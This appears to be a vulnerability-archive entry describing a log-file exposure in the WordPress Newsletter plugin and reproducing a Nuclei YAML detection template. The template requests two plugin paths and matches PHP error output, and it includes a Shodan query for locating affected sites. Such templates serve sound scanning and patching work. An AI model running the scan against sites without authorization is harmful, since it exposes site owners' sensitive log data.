---
title: 'wp-newsletter-log-exposure: WordPress Newsletter - Log File Exposure'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Newsletter
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-newsletter-log-exposure.yaml
biupoc_url: https://poc.biu.life/ti/c8Wpc_RNi78bAJDahqC_Zc0_WNzKNcOcSkwd79_xLviGq-XflL-Nm5E9PwGueSI1_LZllC2vgu_ayIoq5CjjamLBj_-tagU0d-uaBVyYlLk
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-newsletter-log-exposure.yaml
- https://wpscan.com/plugin/newsletters-lite/
- https://blog.detectify.com/industry-insights/gehaxelt-how-wordpress-plugins-leak-sensitive-information-without-you-noticing/
- https://www.thenewsletterplugin.com/documentation/troubleshooting/system-tools/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/exposures/logs/wp-newsletter-log-exposure.yaml
---

# wp-newsletter-log-exposure: WordPress Newsletter - Log File Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/c8Wpc_RNi78bAJDahqC_Zc0_WNzKNcOcSkwd79_xLviGq-XflL-Nm5E9PwGueSI1_LZllC2vgu_ayIoq5CjjamLBj_-tagU0d-uaBVyYlLk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Newsletter
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The Newsletters plugin for WordPress is vulnerable to Sensitive Information Exposure in all versions up to, and including, 4.9.5. This makes it possible for unauthenticated attackers to extract potentially sensitive information from log files.

## PoC

```yaml
id: wp-newsletter-log-exposure

info:
  name: WordPress Newsletter - Log File Exposure
  author: pussycat0x
  severity: medium
  description: |
    The Newsletters plugin for WordPress is vulnerable to Sensitive Information Exposure in all versions up to, and including, 4.9.5. This makes it possible for unauthenticated attackers to extract potentially sensitive information from log files.
  reference:
    - https://wpscan.com/vulnerability/334e02e9-fcbd-47fe-b7ab-079dd525b396/
  metadata:
    shodan-query: http.html:"/wp-content/plugins/newsletter/"
  tags: wordpress,wp-plugin,newsletter,logs,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/newsletter/error_log"
      - "{{BaseURL}}/wp-content/plugins/newsletter/classes/Newsletter/Logs.php"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'regex("\\[\\d{2}-[A-Za-z]{3}-\\d{4} \\d{2}:\\d{2}:\\d{2}", body)'
          - 'contains_any(body, "PHP Fatal error:", "PHP Warning:", "PHP Notice:", "PHP Parse error:")'
        condition: and
# digest: 4a0a00473045022100b981842fed02772f48f20ca2df28eab07d7672906b6d55dab8092961b064ccaa02200bbe0d66bfe2292d28cf34d3619ef7d8e705988dca4e8a688779b5c75a1ff119:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-newsletter-log-exposure-wordpress-newsletter-log-file-exposure.yaml`](../../pocs/2026/2026_wp-newsletter-log-exposure-wordpress-newsletter-log-file-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/wp-newsletter-log-exposure.yaml
- https://wpscan.com/plugin/newsletters-lite/
- https://blog.detectify.com/industry-insights/gehaxelt-how-wordpress-plugins-leak-sensitive-information-without-you-noticing/
- https://www.thenewsletterplugin.com/documentation/troubleshooting/system-tools/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/exposures/logs/wp-newsletter-log-exposure.yaml
